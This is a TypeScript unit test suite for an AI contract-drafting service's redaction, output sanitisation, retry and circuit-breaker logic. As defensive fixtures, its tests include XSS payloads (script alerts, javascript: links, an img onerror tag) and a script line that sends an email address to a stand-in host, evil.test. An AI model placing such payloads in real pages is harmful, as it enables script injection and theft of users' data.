import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import {
  FakeProvider,
  GeminiProvider,
} from '../../src/services/ai/provider.js';
import { redactText, sanitizeTitleText, stripHtmlToText } from '../../src/services/ai/redactor.js';
import {
  AI_LEGAL_DISCLAIMER,
  AI_SOURCE_GROUNDING_NOTE,
  parseAndSanitizeModeOutput,
} from '../../src/services/ai/prompts.js';
import { evaluateCategoryChecklist } from '../../src/services/ai/checklist.js';
import { DEFAULT_CATEGORY_CHECKLISTS } from '../../src/constants/ai-checklists.js';
import {
  chatRequestSchema,
  draftClauseRequestSchema,
  renameConversationSchema,
} from '../../src/api/validators/ai.validator.js';
import { prisma } from '../../src/config/db.js';
import { aiService } from '../../src/services/ai/ai.service.js';
import {
  resetAiCircuitBreaker,
  resetServiceClock,
  setAiProviderOverride,
  setAiRetryDelayOverride,
  setServiceClock,
} from '../../test-support/test-overrides.js';

describe('Phase 9B — AI Provider, Redaction, Output Sanitization, Resilience & Checklist Unit Suite', () => {
  beforeEach(() => {
    resetAiCircuitBreaker(aiService);
    setAiRetryDelayOverride(aiService, 5);
  });

  afterEach(() => {
    setAiProviderOverride(aiService, null);
    resetAiCircuitBreaker(aiService);
    resetServiceClock(aiService);
  });

  it('unconfigured GeminiProvider rejects cleanly with 503 AI_NOT_CONFIGURED without network calls', async () => {
    const noKeyProvider = new GeminiProvider({ apiKey: '', model: 'gemini-2.5-flash' });
    await expect(
      noKeyProvider.generate({
        system: 'test',
        messages: [{ role: 'user', text: 'hello' }],
        maxOutputTokens: 200,
        temperature: 0.2,
        timeoutMs: 1000,
      }),
    ).rejects.toMatchObject({ statusCode: 503, code: 'AI_NOT_CONFIGURED' });

    const noModelProvider = new GeminiProvider({ apiKey: 'test-key-xyz', model: '' });
    await expect(
      noModelProvider.generate({
        system: 'test',
        messages: [{ role: 'user', text: 'hello' }],
        maxOutputTokens: 200,
        temperature: 0.2,
        timeoutMs: 1000,
      }),
    ).rejects.toMatchObject({ statusCode: 503, code: 'AI_NOT_CONFIGURED' });
  });

  it('FakeProvider conforms to AIProvider, handles timeout and client AbortSignal cancellation', async () => {
    const fake = new FakeProvider('fake-unit-v1');
    const okRes = await fake.generate({
      system: 'MODE:draft-clause',
      messages: [{ role: 'user', text: 'Draft confidentiality clause' }],
      maxOutputTokens: 500,
      temperature: 0.2,
      timeoutMs: 1000,
    });
    expect(okRes.provider).toBe('fake');
    expect(okRes.model).toBe('fake-unit-v1');
    expect(JSON.parse(okRes.text).mode).toBe('draft-clause');

    // Timeout
    fake.queueBehavior({ type: 'response', text: '{}', delayMs: 250 });
    await expect(
      fake.generate({
        system: 'MODE:chat',
        messages: [{ role: 'user', text: 'slow' }],
        maxOutputTokens: 200,
        temperature: 0.2,
        timeoutMs: 30,
      }),
    ).rejects.toMatchObject({ statusCode: 504, code: 'AI_TIMEOUT', retryable: true });

    // External AbortSignal disconnect
    const ac = new AbortController();
    fake.queueBehavior({ type: 'response', text: '{}', delayMs: 300 });
    queueMicrotask(() => ac.abort(new Error('Client gone')));
    await expect(
      fake.generate({
        system: 'MODE:chat',
        messages: [{ role: 'user', text: 'cancel me' }],
        maxOutputTokens: 200,
        temperature: 0.2,
        timeoutMs: 1000,
        signal: ac.signal,
      }),
    ).rejects.toMatchObject({ statusCode: 499, code: 'AI_REQUEST_CANCELLED', retryable: false });
  });

  it('strips emails, phones, SSN/government IDs before sending while keeping financial/section figures intact', () => {
    const raw =
      '<p>Section 2.1: Total fee is $12,500.00 USD. Contact alice.smith@acme-corp.io or +1 (415) 555-0199 / +44 20 7946 0958. Reference SSN: 123-45-6789 and Passport No: A9845123.</p>';
    const res = redactText(raw);

    expect(res.redactedText).not.toContain('alice.smith@acme-corp.io');
    expect(res.redactedText).not.toContain('555-0199');
    expect(res.redactedText).not.toContain('7946 0958');
    expect(res.redactedText).not.toContain('123-45-6789');
    expect(res.redactedText).not.toContain('A9845123');
    expect(res.redactedText).toContain('[REDACTED_EMAIL]');
    expect(res.redactedText).toContain('[REDACTED_PHONE]');
    expect(res.redactedText).toContain('[REDACTED_GOV_ID]');
    expect(res.redactedText).toContain('$12,500.00 USD');
    expect(res.redactedText).toContain('Section 2.1');
    expect(res.counts.emails).toBe(1);
    expect(res.counts.phones).toBe(2);
    expect(res.counts.govtIds).toBeGreaterThanOrEqual(2);
  });

  it('sanitizes XSS HTML/Markdown links in structured output and always overwrites server disclaimer & grounding note', () => {
    const hostileOutput = JSON.stringify({
      mode: 'explain-clause',
      summary:
        'Summary <script>alert(1)</script> see [bad link](javascript:alert(2)) and <b>text</b>.',
      keyObligations: ['<img src=x onerror=alert(3)> Keep confidential'],
      potentialAmbiguities: ['None'],
      groundedInSourceOnly: true,
      disclaimer: 'FAKE MODEL OVERRIDE DISCLAIMER - FULLY LEGALLY BINDING!',
    });

    const clean = parseAndSanitizeModeOutput('explain-clause', hostileOutput);
    expect(clean.disclaimer).toBe(AI_LEGAL_DISCLAIMER);
    expect(clean.sourceGroundingNote).toBe(AI_SOURCE_GROUNDING_NOTE);
    expect(String(clean.summary)).not.toContain('<script>');
    expect(String(clean.summary)).not.toContain('javascript:');
    expect(String(clean.summary)).toContain('bad link');
    expect(String((clean.keyObligations as string[])[0])).not.toContain('<img');
    expect(String((clean.keyObligations as string[])[0])).toContain('&lt;img');
  });

  it('computes missing sections deterministically against checklist across all 9 default categories and handles custom category', async () => {
    expect(Object.keys(DEFAULT_CATEGORY_CHECKLISTS)).toHaveLength(9);

    // Partial NDA clauses -> detects missing sections reliably
    const ndaCategory = await prisma.agreementCategory.findFirst({
      where: { slug: 'nda', organizationId: null },
    });
    expect(ndaCategory).not.toBeNull();

    const partialEval = await evaluateCategoryChecklist({
      categoryId: ndaCategory!.id,
      categorySlug: 'nda',
      categoryName: 'Non-Disclosure Agreement',
      clauses: [
        {
          title: 'Definition of Confidential Information',
          content: 'Confidential Information includes all proprietary business and technical data.',
        },
      ],
    });
    expect(partialEval.hasChecklist).toBe(true);
    expect(partialEval.presentSections).toContain('Definition of Confidential Information');
    expect(partialEval.missingSections.some((m) => m.key === 'governing_law')).toBe(true);

    // Full NDA coverage -> 0 missing sections
    const fullEval = await evaluateCategoryChecklist({
      categoryId: ndaCategory!.id,
      categorySlug: 'nda',
      categoryName: 'Non-Disclosure Agreement',
      clauses: [
        { title: 'Confidential Information', content: 'Proprietary non-public disclosures.' },
        { title: 'Exclusions', content: 'Exclusions for public domain and independently developed data.' },
        { title: 'Non-Disclosure', content: 'Non-use and strict reasonable care.' },
        { title: 'Term & Survival', content: 'Term lasts 3 years after expiration.' },
        { title: 'Return', content: 'Return or destruction on request.' },
        { title: 'Equitable Remedies', content: 'Injunctive relief for irreparable harm.' },
        { title: 'Governing Law', content: 'Delaware governing law and jurisdiction.' },
      ],
    });
    expect(fullEval.missingSections).toHaveLength(0);

    // Unknown/custom category without checklist -> safe fallback
    const customEval = await evaluateCategoryChecklist({
      categoryId: '00000000-0000-4000-8000-000000001234',
      categorySlug: 'custom-unmapped-type',
      categoryName: 'Custom Agreement',
      clauses: [{ title: 'Scope', content: 'Custom work' }],
    });
    expect(customEval.hasChecklist).toBe(false);
    expect(customEval.missingSections).toEqual([]);
  });

  it('enforces circuit breaker after 5 upstream failures and recovers after cooldown', async () => {
    const fake = new FakeProvider();
    let nowMs = 1_700_000_000_000;
    setServiceClock(aiService, { now: () => new Date(nowMs) });
    setAiProviderOverride(aiService, fake);

    const callResilience = (aiService as any).callWithResilience.bind(aiService);

    for (let i = 0; i < 5; i++) {
      // Queue non-retryable or double-retryable error so retry exhausts quickly
      fake.queueBehavior({
        type: 'error',
        statusCode: 502,
        code: 'AI_UPSTREAM_UNAVAILABLE',
        message: 'Downstream error',
        retryable: false,
      });
      await expect(
        callResilience(fake, {
          system: 'MODE:chat',
          messages: [{ role: 'user', text: 'hi' }],
          maxOutputTokens: 100,
          temperature: 0.2,
          timeoutMs: 500,
        }),
      ).rejects.toThrow('Downstream error');
    }

    // 6th call immediately trips open circuit without calling provider
    const reqCountBefore = fake.capturedRequests.length;
    await expect(
      callResilience(fake, {
        system: 'MODE:chat',
        messages: [{ role: 'user', text: 'blocked by circuit' }],
        maxOutputTokens: 100,
        temperature: 0.2,
        timeoutMs: 500,
      }),
    ).rejects.toMatchObject({ statusCode: 503, code: 'AI_CIRCUIT_OPEN', retryAfterSeconds: 60 });
    expect(fake.capturedRequests.length).toBe(reqCountBefore);

    // Advance past 60s cooldown -> succeeds and closes circuit
    nowMs += 61_000;
    const recovered = await callResilience(fake, {
      system: 'MODE:chat',
      messages: [{ role: 'user', text: 'recover now' }],
      maxOutputTokens: 100,
      temperature: 0.2,
      timeoutMs: 500,
    });
    expect(recovered.provider).toBe('fake');
  });

  it('enforces AI request Zod .max() caps and sanitizes derived conversation titles', () => {
    expect(draftClauseRequestSchema.safeParse({ prompt: 'a'.repeat(65001) }).success).toBe(false);
    expect(chatRequestSchema.safeParse({ prompt: 'hi', draftContext: { clauses: Array.from({ length: 201 }, () => ({ title: 'T', content: 'C' })) } }).success).toBe(false);
    expect(renameConversationSchema.safeParse({ title: 'x'.repeat(121) }).success).toBe(false);

    expect(sanitizeTitleText('<b>NDA</b> <script>x</script>\nReview for 2026', 30)).toContain('NDA Review for 2026');
    expect(stripHtmlToText('<p>Hello &amp; Welcome</p>')).toBe('Hello & Welcome');
  });

  it('strips HTML <script> and <style> block inner contents during redaction (commit b615c45 regression test)', () => {
    const hostile =
      '<style>.hidden{color:red;}</style><script>fetch("https://evil.test?e=leaked@example.com")</script><p>Standard notice for jane@acme.com.</p>';
    const redacted = redactText(hostile);
    expect(redacted.redactedText).not.toContain('hidden');
    expect(redacted.redactedText).not.toContain('fetch(');
    expect(redacted.redactedText).not.toContain('steal');
    expect(redacted.redactedText).not.toContain('jane@acme.com');
    expect(redacted.redactedText).toContain('Standard notice for [REDACTED_EMAIL].');
    expect(sanitizeTitleText('NDA <style>body{display:none}</style><script>alert(9)</script> Clause')).toBe('NDA Clause');
  });

  it('injects immutable server disclaimer even when model completely omits disclaimer field', () => {
    const omittedOutput = JSON.stringify({
      mode: 'draft-clause',
      title: 'Notices',
      clauseText: 'All notices shall be in writing.',
      explanation: 'Standard written notice clause.',
      cautions: [],
    });
    const parsed = parseAndSanitizeModeOutput('draft-clause', omittedOutput);
    expect(parsed.disclaimer).toBe(AI_LEGAL_DISCLAIMER);
  });

  it('retries once with backoff on retryable 429/5xx/timeout errors and never retries non-retryable 4xx errors', async () => {
    const fake = new FakeProvider();
    setAiProviderOverride(aiService, fake);
    const callResilience = (aiService as any).callWithResilience.bind(aiService);

    for (const [status, code] of [
      [429, 'AI_UPSTREAM_RATE_LIMITED'],
      [503, 'AI_UPSTREAM_UNAVAILABLE'],
      [504, 'AI_TIMEOUT'],
    ] as const) {
      fake.reset();
      fake.queueBehavior(
        { type: 'error', statusCode: status, code, message: `Transient ${status}`, retryable: true },
        { type: 'response', text: JSON.stringify({ mode: 'chat', reply: `Recovered after ${status}`, followUpQuestions: [] }) },
      );
      const res = await callResilience(fake, {
        system: 'MODE:chat',
        messages: [{ role: 'user', text: 'hello' }],
        maxOutputTokens: 100,
        temperature: 0.2,
        timeoutMs: 500,
      });
      expect(fake.capturedRequests).toHaveLength(2);
      expect(JSON.parse(res.text).reply).toBe(`Recovered after ${status}`);
    }

    // Non-retryable 4xx stops immediately after 1 attempt
    fake.reset();
    fake.queueBehavior({
      type: 'error',
      statusCode: 400,
      code: 'AI_INVALID_REQUEST',
      message: 'Malformed upstream request',
      retryable: false,
    });
    await expect(
      callResilience(fake, {
        system: 'MODE:chat',
        messages: [{ role: 'user', text: 'bad' }],
        maxOutputTokens: 100,
        temperature: 0.2,
        timeoutMs: 500,
      }),
    ).rejects.toMatchObject({ statusCode: 400, code: 'AI_INVALID_REQUEST' });
    expect(fake.capturedRequests).toHaveLength(1);
  });

  it('computes deterministic checklist gaps for every one of the 9 default categories', async () => {
    const slugs = Object.keys(DEFAULT_CATEGORY_CHECKLISTS);
    expect(slugs).toHaveLength(9);

    for (const slug of slugs) {
      const cat = await prisma.agreementCategory.findFirst({ where: { slug, organizationId: null } });
      expect(cat).not.toBeNull();

      // Empty clauses -> every expected checklist item is flagged as missing
      const emptyEval = await evaluateCategoryChecklist({
        categoryId: cat!.id,
        categorySlug: slug,
        categoryName: cat!.name,
        clauses: [],
      });
      expect(emptyEval.hasChecklist).toBe(true);
      expect(emptyEval.missingSections.length).toBe(DEFAULT_CATEGORY_CHECKLISTS[slug].length);

      // Clauses matching each expected item's first keyword -> 0 missing sections
      const fullClauses = DEFAULT_CATEGORY_CHECKLISTS[slug].map((spec) => ({
        title: spec.label,
        content: `Agreement text explicitly addresses ${spec.keywords[0]}.`,
      }));
      const fullEval = await evaluateCategoryChecklist({
        categoryId: cat!.id,
        categorySlug: slug,
        categoryName: cat!.name,
        clauses: fullClauses,
      });
      expect(fullEval.missingSections).toHaveLength(0);
    }
  });
});
